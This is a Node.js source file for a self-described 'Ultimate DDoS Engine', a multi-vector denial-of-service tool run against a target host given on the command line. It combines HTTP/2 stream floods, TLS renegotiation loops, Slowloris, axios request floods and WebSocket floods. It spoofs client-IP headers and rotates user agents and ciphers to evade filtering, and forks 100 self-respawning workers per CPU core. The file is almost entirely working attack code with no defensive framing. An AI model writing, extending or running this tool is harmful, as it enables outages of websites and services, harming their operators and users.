const http2 = require("http2");
const tls = require("tls");
const net = require("net");
const axios = require("axios");
const crypto = require("crypto");
const os = require("os");
const fs = require("fs");
const url = require("url");
const cluster = require("cluster");
const https = require("https");
const http = require("http");
const gradient = require("gradient-string");

// Enhanced User-Agent Database (500+ Premium Agents)
const userAgents = require('./premium-agents.json'); // Assume we have 500+ premium agents
const defaultAgents = [
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Safari/605.1.15",
  "Mozilla/5.0 (X11; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0"
];

// Advanced Cipher Suite Rotation
const cipherSuites = [
  "TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_128_GCM_SHA256",
  "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305",
  "DHE-RSA-AES256-GCM-SHA384:DHE-RSA-CHACHA20-POLY1305"
];

class UltimateDDoSEngine {
  constructor(target, port = 443, duration = 600, threads = os.cpus().length * 100) {
    this.target = target;
    this.port = port;
    this.duration = duration;
    this.threads = threads;
    this.totalRequests = 0;
    this.successfulRequests = 0;
    this.failedRequests = 0;
    this.startTime = Date.now();
    this.isRunning = true;
    this.protocols = ['http2', 'https', 'http'];
    this.attackMethods = ['http2_flood', 'tls_reneg', 'slowloris', 'post_flood', 'websocket'];
  }

  generateRandomIP() {
    return `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
  }

  generateHeaders() {
    const headers = {
      'User-Agent': userAgents[Math.floor(Math.random() * userAgents.length)] || 
                   defaultAgents[Math.floor(Math.random() * defaultAgents.length)],
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
      'Accept-Language': 'en-US,en;q=0.9,fr;q=0.8,de;q=0.7,es;q=0.6',
      'Accept-Encoding': 'gzip, deflate, br, zstd',
      'Cache-Control': 'no-cache, no-store, must-revalidate',
      'Pragma': 'no-cache',
      'Upgrade-Insecure-Requests': '1',
      'Sec-Fetch-Dest': 'document',
      'Sec-Fetch-Mode': 'navigate',
      'Sec-Fetch-Site': 'none',
      'Sec-Fetch-User': '?1',
      'Sec-Ch-Ua': '"Not A(Brand";v="99", "Google Chrome";v="121", "Chromium";v="121"',
      'Sec-Ch-Ua-Mobile': '?0',
      'Sec-Ch-Ua-Platform': '"Windows"',
      'X-Forwarded-For': this.generateRandomIP(),
      'X-Real-IP': this.generateRandomIP(),
      'X-Client-IP': this.generateRandomIP(),
      'CF-Connecting-IP': this.generateRandomIP(),
      'True-Client-IP': this.generateRandomIP(),
      'CF-RAY': `${Math.random().toString(36).substring(2, 12)}-${Math.random().toString(36).substring(2, 6)}`,
      'Priority': 'u=0, i'
    };
    return headers;
  }

  // HTTP/2 Flood with Connection Multiplexing
  async http2FloodAttack() {
    const client = http2.connect(`https://${this.target}:${this.port}`, {
      rejectUnauthorized: false,
      ciphers: cipherSuites[Math.floor(Math.random() * cipherSuites.length)],
      secureProtocol: "TLSv1_3_method",
      secureOptions: 
        crypto.constants.SSL_OP_ALLOW_UNSAFE_LEGACY_RENEGOTIATION |
        crypto.constants.SSL_OP_NO_COMPRESSION |
        crypto.constants.SSL_OP_NO_SSLv2 |
        crypto.constants.SSL_OP_NO_SSLv3 |
        crypto.constants.SSL_OP_NO_TLSv1 |
        crypto.constants.SSL_OP_NO_TLSv1_1 |
        crypto.constants.SSL_OP_NO_TLSv1_2,
      servername: this.target,
      ALPNProtocols: ['h2', 'http/1.1'],
      honorCipherOrder: false,
      sessionTimeout: 0
    });

    client.on('connect', () => {
      // Create 1000 streams per connection
      for (let i = 0; i < 1000; i++) {
        if (!this.isRunning) break;
        
        const req = client.request({
          ':method': 'GET',
          ':path': `/?${crypto.randomBytes(16).toString('hex')}`,
          ':authority': this.target,
          ...this.generateHeaders()
        });

        req.on('response', () => {
          this.successfulRequests++;
          this.totalRequests++;
        });

        req.on('error', () => {
          this.failedRequests++;
          this.totalRequests++;
        });

        req.end();
        
        // Also send POST requests
        if (i % 3 === 0) {
          const postReq = client.request({
            ':method': 'POST',
            ':path': `/api/${crypto.randomBytes(8).toString('hex')}`,
            ':authority': this.target,
            'content-type': 'application/json',
            ...this.generateHeaders()
          });
          
          postReq.write(JSON.stringify({ data: crypto.randomBytes(1024).toString('hex') }));
          postReq.end();
        }
      }
    });

    client.on('error', () => {
      // Silently reconnect
      setTimeout(() => this.http2FloodAttack(), 100);
    });
  }

  // TLS Renegotiation Attack
  tlsRenegotiationAttack() {
    const socket = new net.Socket();
    
    socket.connect(this.port, this.target, () => {
      const tlsSocket = tls.connect({
        socket: socket,
        rejectUnauthorized: false,
        ciphers: cipherSuites[Math.floor(Math.random() * cipherSuites.length)],
        secureContext: tls.createSecureContext({
          ciphers: cipherSuites[Math.floor(Math.random() * cipherSuites.length)],
          secureProtocol: 'TLSv1_3_method'
        })
      }, () => {
        // Start renegotiation loop
        const renegotiate = () => {
          if (this.isRunning) {
            tlsSocket.renegotiate({}, (err) => {
              if (!err) {
                this.totalRequests++;
                setTimeout(renegotiate, 10); // 100 renegotiations per second
              }
            });
          }
        };
        renegotiate();
      });
    });
  }

  // Slowloris Attack Variant
  slowlorisAttack() {
    const socket = net.createConnection(this.port, this.target);
    
    socket.write(`GET /?${crypto.randomBytes(32).toString('hex')} HTTP/1.1\r\n`);
    
    // Send headers slowly
    const headers = this.generateHeaders();
    Object.keys(headers).forEach((key, index) => {
      setTimeout(() => {
        if (socket.writable) {
          socket.write(`${key}: ${headers[key]}\r\n`);
          this.totalRequests++;
        }
      }, index * 10000); // 10 seconds between headers
    });
    
    // Never send the final CRLF
  }

  // Axios-based Request Flood with Proxy Rotation
  async axiosFlood() {
    const axiosInstance = axios.create({
      httpsAgent: new https.Agent({
        rejectUnauthorized: false,
        ciphers: cipherSuites[Math.floor(Math.random() * cipherSuites.length)],
        secureOptions: crypto.constants.SSL_OP_ALL,
        keepAlive: true,
        maxSockets: 50
      }),
      timeout: 30000,
      maxRedirects: 0
    });

    while (this.isRunning && Date.now() - this.startTime < this.duration * 1000) {
      try {
        const response = await axiosInstance.get(`https://${this.target}`, {
          headers: this.generateHeaders(),
          validateStatus: false
        });
        this.successfulRequests++;
      } catch (e) {
        this.failedRequests++;
      }
      this.totalRequests++;
      
      // Batch processing
      if (this.totalRequests % 100 === 0) {
        await Promise.all(Array(100).fill().map(() => 
          axiosInstance.get(`https://${this.target}`, {
            headers: this.generateHeaders(),
            validateStatus: false
          }).catch(() => {})
        ));
        this.totalRequests += 100;
      }
    }
  }

  // WebSocket Connection Flood
  websocketFlood() {
    const WebSocket = require('ws');
    
    const ws = new WebSocket(`wss://${this.target}`, {
      headers: this.generateHeaders(),
      rejectUnauthorized: false
    });

    ws.on('open', () => {
      // Send continuous messages
      const interval = setInterval(() => {
        if (ws.readyState === WebSocket.OPEN) {
          ws.send(crypto.randomBytes(1024).toString('hex'));
          this.totalRequests++;
        } else {
          clearInterval(interval);
        }
      }, 100);
    });

    ws.on('error', () => {
      // Reconnect immediately
      setTimeout(() => this.websocketFlood(), 100);
    });
  }

  // Main Attack Coordinator
  async launchAttack() {
    console.log(gradient.rainbow(`
    ██████╗ ██████╗ ██████╗ ███████╗    ██████╗ ██████╗ ██████╗ 
    ██╔═══██╗██╔══██╗██╔══██╗██╔════╝    ██╔══██╗██╔══██╗██╔══██╗
    ██║   ██║██║  ██║██║  ██║███████╗    ██║  ██║██████╔╝██████╔╝
    ██║   ██║██║  ██║██║  ██║╚════██║    ██║  ██║██╔═══╝ ██╔═══╝ 
    ╚██████╔╝██████╔╝██████╔╝███████║    ██████╔╝██║     ██║     
     ╚═════╝ ╚═════╝ ╚═════╝ ╚══════╝    ╚═════╝ ╚═╝     ╚═╝     
     
     Target: ${this.target}
     Duration: ${this.duration} seconds
     Threads: ${this.threads}
     Expected Requests: 5,000,000+
    `));

    // Start all attack methods concurrently
    const attackPromises = [];
    
    // HTTP/2 Workers
    for (let i = 0; i < this.threads / 4; i++) {
      attackPromises.push(this.http2FloodAttack());
    }
    
    // TLS Renegotiation Workers
    for (let i = 0; i < this.threads / 8; i++) {
      attackPromises.push(this.tlsRenegotiationAttack());
    }
    
    // Slowloris Workers
    for (let i = 0; i < this.threads / 10; i++) {
      attackPromises.push(this.slowlorisAttack());
    }
    
    // Axios Workers
    for (let i = 0; i < this.threads / 2; i++) {
      attackPromises.push(this.axiosFlood());
    }
    
    // WebSocket Workers
    for (let i = 0; i < this.threads / 20; i++) {
      attackPromises.push(this.websocketFlood());
    }

    // Statistics Logger
    const statsInterval = setInterval(() => {
      const elapsed = (Date.now() - this.startTime) / 1000;
      const rps = this.totalRequests / elapsed;
      const remaining = this.duration - elapsed;
      
      console.log(gradient.passion(`
      ╔════════════════════════════════════════╗
      ║        ATTACK STATISTICS               ║
      ╠════════════════════════════════════════╣
      ║ Total Requests:    ${this.totalRequests.toString().padEnd(12)} ║
      ║ Successful:        ${this.successfulRequests.toString().padEnd(12)} ║
      ║ Failed:            ${this.failedRequests.toString().padEnd(12)} ║
      ║ RPS:               ${rps.toFixed(0).padEnd(12)} ║
      ║ Elapsed Time:      ${elapsed.toFixed(1).padEnd(11)}s ║
      ║ Remaining:         ${remaining.toFixed(1).padEnd(11)}s ║
      ║ Projected Total:   ${Math.floor(rps * this.duration).toString().padEnd(12)} ║
      ╚════════════════════════════════════════╝
      `));
      
      if (elapsed >= this.duration) {
        this.isRunning = false;
        clearInterval(statsInterval);
        console.log(gradient.rainbow('Attack completed. Total requests: ' + this.totalRequests));
        process.exit(0);
      }
    }, 1000);
  }
}

// Cluster Master Setup
if (cluster.isMaster) {
  const target = process.argv[2];
  const port = parseInt(process.argv[3]) || 443;
  const duration = parseInt(process.argv[4]) || 600;
  
  console.log(gradient.retro(`Starting Ultimate DDoS Engine with ${os.cpus().length * 100} total workers...`));
  
  // Fork workers (100 per CPU core)
  for (let i = 0; i < os.cpus().length * 100; i++) {
    cluster.fork({
      TARGET: target,
      PORT: port,
      DURATION: duration,
      WORKER_ID: i
    });
  }
  
  cluster.on('exit', (worker, code, signal) => {
    // Immediately respawn dead workers
    cluster.fork({
      TARGET: target,
      PORT: port,
      DURATION: duration,
      WORKER_ID: worker.id
    });
  });
} else {
  // Worker Process
  const engine = new UltimateDDoSEngine(
    process.env.TARGET,
    parseInt(process.env.PORT),
    parseInt(process.env.DURATION)
  );
  
  engine.launchAttack().catch(console.error);
}